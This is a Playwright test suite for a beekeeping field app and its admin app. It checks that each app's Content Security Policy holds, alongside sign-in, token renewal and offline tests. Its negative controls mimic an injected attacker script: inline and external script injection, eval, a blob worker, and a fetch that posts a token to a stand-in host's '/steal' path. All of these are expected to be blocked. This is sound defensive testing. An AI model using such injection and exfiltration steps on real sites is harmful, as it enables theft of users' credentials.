import type { Page } from "@playwright/test";
import { expect, test, type CspGuard } from "../tests/fixtures";
import { apiariesTab, enableSemantics, gotoAppRoot } from "../tests/helpers";
import { signInToPwa } from "./pwa";
import {
  ADMIN_ORIGIN,
  APP_ORIGIN,
  AUTH_ORIGIN,
  startStubGateway,
  type StubGateway,
} from "./stub-gateway";

/**
 * Both web apps work under the CSP their images enforce, and the CSP really
 * blocks (#462, NFR-SEC-1, NFR-TST-1).
 *
 * Two halves, and neither means much alone. The flows drive the real bundles
 * from the real images (wasm, workers, sign-in, sync, map tiles) while
 * `fixtures.ts` fails the test on any violation. The negative controls try what
 * an injected script would try, on the same live pages, and require the browser
 * to refuse; without them a policy that never applied would pass the first half.
 */
const pwaUpstream = process.env.CSP_PWA_UPSTREAM;
const adminUpstream = process.env.CSP_ADMIN_UPSTREAM;

let gateway: StubGateway;

test.beforeAll(async () => {
  if (!pwaUpstream || !adminUpstream) {
    throw new Error("set CSP_PWA_UPSTREAM and CSP_ADMIN_UPSTREAM to the two running web images");
  }
  gateway = await startStubGateway({ pwa: pwaUpstream, admin: adminUpstream });
});

test.afterAll(() => gateway?.close());

// Reserved (RFC 6761), so it can never become a host either app legitimately
// calls. Answered with a permissive 200 by `routeForbiddenHost`, so the only
// thing that can stop a request to it is the policy.
const FORBIDDEN_ORIGIN = "https://csp-negative-control.invalid";

async function routeForbiddenHost(page: Page): Promise<string[]> {
  const reached: string[] = [];
  await page.route(`${FORBIDDEN_ORIGIN}/**`, (route) => {
    reached.push(route.request().url());
    return route.fulfill({
      status: 200,
      contentType: "text/javascript",
      headers: {
        "access-control-allow-origin": "*",
        "cross-origin-resource-policy": "cross-origin",
      },
      body: "window.__forbiddenScriptRan = true;",
    });
  });
  return reached;
}

/** What an attacker with a foothold in the page would try. All of it must fail. */
async function expectAttacksBlocked(page: Page, csp: CspGuard) {
  const reached = await routeForbiddenHost(page);
  expect(csp.take(), "the app itself violated the policy before the attacks began").toEqual([]);

  const outcome = await page.evaluate(async (origin) => {
    const settled = (script: HTMLScriptElement) =>
      new Promise<void>((resolve) => {
        script.onload = script.onerror = () => resolve();
        document.head.append(script);
        // An inline script fires neither event when it is refused.
        setTimeout(resolve, 2_000);
      });

    const inline = document.createElement("script");
    inline.textContent = "window.__inlineScriptRan = true;";
    await settled(inline);

    const external = document.createElement("script");
    external.src = `${origin}/payload.js`;
    external.crossOrigin = "anonymous";
    await settled(external);

    const exfiltrated = await fetch(`${origin}/steal`, { method: "POST", body: "token" }).then(
      () => true,
      () => false,
    );

    let evaluated = true;
    try {
      (0, eval)("1");
    } catch {
      evaluated = false;
    }

    const ran = window as unknown as Record<string, unknown>;
    return {
      inlineScriptRan: ran.__inlineScriptRan === true,
      forbiddenScriptRan: ran.__forbiddenScriptRan === true,
      exfiltrated,
      evaluated,
    };
  }, FORBIDDEN_ORIGIN);

  expect(outcome).toEqual({
    inlineScriptRan: false,
    forbiddenScriptRan: false,
    exfiltrated: false,
    evaluated: false,
  });
  expect(reached, "a request to a forbidden host left the page").toEqual([]);

  // Refused BY THE POLICY, not for some other reason, and enforced.
  const seen: string[] = [];
  await expect
    .poll(() => {
      seen.push(
        ...csp.take().map((violation) => {
          return `${violation.disposition} ${violation.directive} ${violation.blocked}`;
        }),
      );
      return [...new Set(seen)].sort();
    })
    .toEqual(
      [
        `enforce connect-src ${FORBIDDEN_ORIGIN}/steal`,
        "enforce script-src eval",
        "enforce script-src-elem inline",
        `enforce script-src-elem ${FORBIDDEN_ORIGIN}/payload.js`,
      ].sort(),
    );
}

test("each image sends one enforcing policy naming its own environment", async ({ page }) => {
  for (const [origin, connectSrc] of [
    [
      APP_ORIGIN,
      `'self' ${AUTH_ORIGIN} https://server.arcgisonline.com https://tile.openstreetmap.org`,
    ],
    [ADMIN_ORIGIN, `'self' ${AUTH_ORIGIN} ${APP_ORIGIN}`],
  ] as const) {
    const headers = (await page.goto(origin))!.headers();
    expect(headers["content-security-policy"]).toContain(`connect-src ${connectSrc};`);
    expect(headers["content-security-policy-report-only"]).toBeUndefined();
  }
});

test.describe("field app", () => {
  test("signs in, opens the local database, syncs and draws a map", async ({ page }) => {
    const tiles: string[] = [];
    // Stubbed so no runner asks Esri for a tile; a blocked request never gets here.
    await page.route("https://server.arcgisonline.com/**", (route) => {
      tiles.push(route.request().url());
      return route.fulfill({
        status: 200,
        contentType: "image/png",
        headers: { "access-control-allow-origin": "*" },
        body: Buffer.from(
          "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==",
          "base64",
        ),
      });
    });

    await signInToPwa(page);
    // The browser's own address, which the callback's `?` has left (#912).
    await expect.poll(() => page.evaluate(() => location.href)).toBe(`${APP_ORIGIN}/#/home`);
    expect(gateway.hits).toContain(`POST ${AUTH_ORIGIN}/token`);
    // Sent by PowerSync's worker once its wasm database is open, so the worker,
    // the wasm and the connection all survived the policy.
    await expect
      .poll(() => gateway.hits, { timeout: 60_000 })
      .toContain(`POST ${APP_ORIGIN}/sync-stream/sync/stream`);

    await apiariesTab(page).click();
    await page.getByRole("button", { name: "Actions" }).click();
    await page.getByRole("button", { name: "Add apiary" }).click();
    await enableSemantics(page);
    await page.getByText("Set on map", { exact: true }).click();
    await expect.poll(() => tiles.length, { timeout: 30_000 }).toBeGreaterThan(0);
    // Decoding comes after the download and can be refused on its own: outside
    // Chromium it goes through a blob: image. Give a violation time to surface.
    await page.waitForTimeout(2_000);
  });

  // Widget tests cannot see the address bar, which the browser moves before the app is asked.
  test("browser Back over a changed form asks, and Keep restores the address (#968)", async ({
    page,
    context,
  }) => {
    await signInToPwa(page);
    await apiariesTab(page).click();
    await page.getByRole("button", { name: "Actions" }).click();
    await page.getByRole("button", { name: "Add apiary" }).click();
    await enableSemantics(page);
    const form = `${APP_ORIGIN}/#/apiaries/new`;
    await expect.poll(() => page.evaluate(() => location.href)).toBe(form);
    const name = page.getByRole("textbox", { name: "Name", exact: true });
    await name.click();
    await name.pressSequentially("Serra Nova");
    await context.setOffline(true);

    await page.goBack();
    await page.getByRole("button", { name: "Keep editing" }).click();

    await expect.poll(() => page.evaluate(() => location.href)).toBe(form);
    await expect(name).toHaveValue("Serra Nova");

    await page.goBack();
    await page.getByRole("button", { name: "Discard", exact: true }).click();
    await expect(name).toBeHidden();
  });

  // Both tabs redeem the stored token as they boot; the provider accepts it once.
  test("two tabs restored at once both stay signed in (#916)", async ({ page, context }) => {
    await signInToPwa(page);
    const second = await context.newPage();
    const before = gateway.grants.length;

    await Promise.all([page.reload(), second.goto(APP_ORIGIN)]);

    await expect
      .poll(() => gateway.grants.slice(before), { timeout: 30_000 })
      .toEqual(["beekeepingit-pwa refresh_token", "beekeepingit-pwa refresh_token"]);
    for (const tab of [page, second]) {
      await expect(async () => {
        await enableSemantics(tab);
        await expect(tab.getByRole("heading", { name: "Home" })).toBeVisible({ timeout: 1_000 });
      }).toPass({ timeout: 30_000 });
    }

    // Neither tab may have revoked the token they now share.
    await page.reload();
    await expect.poll(() => gateway.grants.length - before, { timeout: 30_000 }).toBe(3);
    await expect(async () => {
      await enableSemantics(page);
      await expect(page.getByRole("heading", { name: "Home" })).toBeVisible({ timeout: 1_000 });
    }).toPass({ timeout: 30_000 });
  });

  // The released app printed nothing at all before (#849).
  test("a failed sign-in leaves one warning in the console", async ({ page }) => {
    const lines: string[] = [];
    page.on("console", (message) => {
      if (message.text().startsWith("WARNING ")) lines.push(message.text());
    });
    await page.route(`${AUTH_ORIGIN}/**/openid-configuration`, (route) => route.abort());
    await gotoAppRoot(page);
    await enableSemantics(page);
    await page.getByRole("button", { name: /sign in/i }).click();

    await expect.poll(() => lines).toHaveLength(1);
    expect(lines[0]).toContain("WARNING [auth] login() failed");
  });

  // The web engine never calls PlatformDispatcher.onError (#849).
  test("signs in, then logs an error nobody caught without its text", async ({ page }) => {
    const lines: string[] = [];
    page.on("console", (message) => lines.push(message.text()));
    page.on("pageerror", (error) => lines.push(`${error.message}\n${error.stack}`));
    await signInToPwa(page);

    // Another tab's write is handled by a listener with nothing to catch it.
    await page.evaluate(() => {
      const read = Storage.prototype.getItem;
      Storage.prototype.getItem = function (key: string) {
        // A thrown string reaches Dart as that string, so it is the error's text.
        if (key === "bk.refresh_token") throw "Colmeia do Ze";
        return read.call(this, key);
      };
      window.dispatchEvent(new StorageEvent("storage"));
    });

    await expect
      .poll(() => lines.filter((line) => line.includes("Uncaught async error")))
      .toHaveLength(1);
    expect(lines.join("\n")).not.toContain("Colmeia");
  });

  // So that an app revoking the wrong token would sign these tests out.
  test("the stub revokes a refresh token for real", async ({ page }) => {
    await signInToPwa(page);
    const status = await page.evaluate(async (auth) => {
      const token = localStorage.getItem("bk.refresh_token")!;
      const answer = await fetch(`${auth}/revoke`, {
        method: "POST",
        body: new URLSearchParams({ token }),
      });
      return answer.status;
    }, AUTH_ORIGIN);
    expect(status).toBe(200);

    await page.reload();
    await expect(async () => {
      await enableSemantics(page);
      await expect(page.getByRole("button", { name: /sign in/i })).toBeVisible({ timeout: 1_000 });
    }).toPass({ timeout: 30_000 });
  });

  test("blocks injected scripts and connections", async ({ page, csp }) => {
    await signInToPwa(page);
    await expectAttacksBlocked(page, csp);
  });

  test("blocks a blob worker, and holds the app's own worker to the policy", async ({
    page,
    csp,
  }) => {
    const reached = await routeForbiddenHost(page);
    await signInToPwa(page);
    const blobWorkerRan = await page.evaluate(
      () =>
        new Promise<boolean>((resolve) => {
          const worker = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"])));
          worker.onmessage = () => resolve(true);
          worker.onerror = () => resolve(false);
        }),
    );
    expect(blobWorkerRan).toBe(false);
    await expect
      .poll(() => csp.take().map((violation) => violation.directive))
      .toEqual(["worker-src"]);

    // A worker's policy comes from its own script's response, not from the page.
    await expect.poll(() => page.workers().length).toBeGreaterThan(0);
    const connected = await page.workers()[0].evaluate(
      (url) =>
        fetch(url).then(
          () => true,
          () => false,
        ),
      `${FORBIDDEN_ORIGIN}/from-worker`,
    );
    expect(connected).toBe(false);
    expect(reached).toEqual([]);
    await expect
      .poll(() => csp.take().map((violation) => [violation.directive, violation.blocked]))
      .toEqual([["connect-src", `${FORBIDDEN_ORIGIN}/from-worker`]]);
  });

  test.describe("from the service worker's cache", () => {
    test.use({ serviceWorkers: "allow" });

    test("still boots offline, still enforcing", async ({ page, context, csp }) => {
      await gotoAppRoot(page);
      await page.evaluate(() => navigator.serviceWorker.ready);
      await page.reload();
      await page.waitForFunction(() => navigator.serviceWorker.controller !== null);
      // The engine is cached on first use, after the page already has its worker.
      // Going offline before that leaves nothing to paint with.
      await expect
        .poll(
          () =>
            page.evaluate(async () => {
              for (const name of await caches.keys()) {
                const keys = await (await caches.open(name)).keys();
                const stored = keys.map((request) => new URL(request.url).pathname);
                if (
                  stored.some((path) => /^\/canvaskit\/.*\.js$/.test(path)) &&
                  stored.some((path) => /^\/canvaskit\/.*\.wasm$/.test(path))
                )
                  return true;
              }
              return false;
            }),
          { timeout: 60_000, message: "the CanvasKit engine was never cached" },
        )
        .toBe(true);

      await context.setOffline(true);
      const response = await page.reload();
      expect(response!.fromServiceWorker()).toBe(true);
      expect(response!.headers()["content-security-policy"]).toContain(AUTH_ORIGIN);
      await enableSemantics(page);
      await expect(page.getByRole("button", { name: /sign in/i })).toBeVisible();

      // Offline a fetch fails anyway, so only the inline half proves anything here.
      csp.take();
      const ran = await page.evaluate(() => {
        const inline = document.createElement("script");
        inline.textContent = "window.__inlineScriptRan = true;";
        document.head.append(inline);
        return "__inlineScriptRan" in window;
      });
      expect(ran).toBe(false);
      await expect
        .poll(() => csp.take().map((violation) => violation.directive))
        .toEqual(["script-src-elem"]);
    });
  });
});

test.describe("admin app", () => {
  async function signInToAdmin(page: Page) {
    await page.goto(ADMIN_ORIGIN);
    await page.getByRole("button", { name: "Sign in" }).click();
    await expect(page.getByRole("heading", { name: "Organisation details" })).toBeVisible();
    await expect(page.getByRole("heading", { name: "Members", exact: true })).toBeVisible();
  }

  test("signs in and loads the organization and its members", async ({ page }) => {
    const before = gateway.hits.length;
    await signInToAdmin(page);
    await expect(page.getByLabel("Organisation name")).toHaveValue("Stub Apiaries");
    const hits = gateway.hits.slice(before);
    expect(hits).toContain(`POST ${AUTH_ORIGIN}/token`);
    expect(hits).toContain(`GET ${APP_ORIGIN}/v1/organizations/me`);
  });

  // A hidden iframe, the library's other way, is refused by the policy (#891).
  test("renews the session with its refresh token, in no iframe", async ({ page }) => {
    const before = gateway.grants.length;
    await signInToAdmin(page);
    await expect
      .poll(() => gateway.grants.slice(before), { timeout: 20_000 })
      .toContain("beekeepingit-admin refresh_token");
    await expect(page.getByRole("heading", { name: "Organisation details" })).toBeVisible();
    expect(page.frames()).toHaveLength(1);
  });

  test("answers a missing bundle chunk with an uncached 404 and every security header", async ({
    page,
  }) => {
    const document = await page.goto(ADMIN_ORIGIN);
    const chunk = /\/assets\/[^"]+\.js/.exec(await document!.text())![0];
    const served = (await page.goto(`${ADMIN_ORIGIN}${chunk}`))!;
    const missing = (await page.goto(`${ADMIN_ORIGIN}/assets/index-STALEHASH.js`))!;

    expect(served.status()).toBe(200);
    expect(served.headers()["cache-control"]).toBe("max-age=31536000, immutable");
    expect(missing.status()).toBe(404);
    expect(missing.headers()["cache-control"]).toBe("no-cache");
    for (const name of [
      "content-security-policy",
      "x-content-type-options",
      "referrer-policy",
      "x-frame-options",
    ]) {
      expect(missing.headers()[name], name).toBeTruthy();
      expect(missing.headers()[name], name).toBe(served.headers()[name]);
    }
  });

  test("blocks injected scripts and connections", async ({ page, csp }) => {
    await signInToAdmin(page);
    await expectAttacksBlocked(page, csp);
  });

  // Not about the policy: the phone layout needs a real browser, and this suite has one (#1087).
  test("shows every member action on a phone, with no sideways scroll", async ({ page }) => {
    await page.setViewportSize({ width: 375, height: 812 });
    await page.route(/\/v1\/organizations\/[^/]+\/members(\?|$)/, (route) =>
      route.fulfill({
        headers: { "access-control-allow-origin": ADMIN_ORIGIN },
        json: {
          data: [{ user_id: "m-1", role: "user", status: "active" }],
          page: { next_cursor: null, limit: 50 },
        },
      }),
    );
    await signInToAdmin(page);

    const row = page.getByRole("table", { name: "Current members" }).getByRole("row").last();
    for (const control of [
      row.getByRole("combobox"),
      row.getByRole("button", { name: /remove/i }),
    ]) {
      await expect(control).toBeVisible();
      const box = (await control.boundingBox())!;
      expect(box.x).toBeGreaterThanOrEqual(0);
      expect(box.x + box.width).toBeLessThanOrEqual(375);
    }
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBe(375);
  });
});
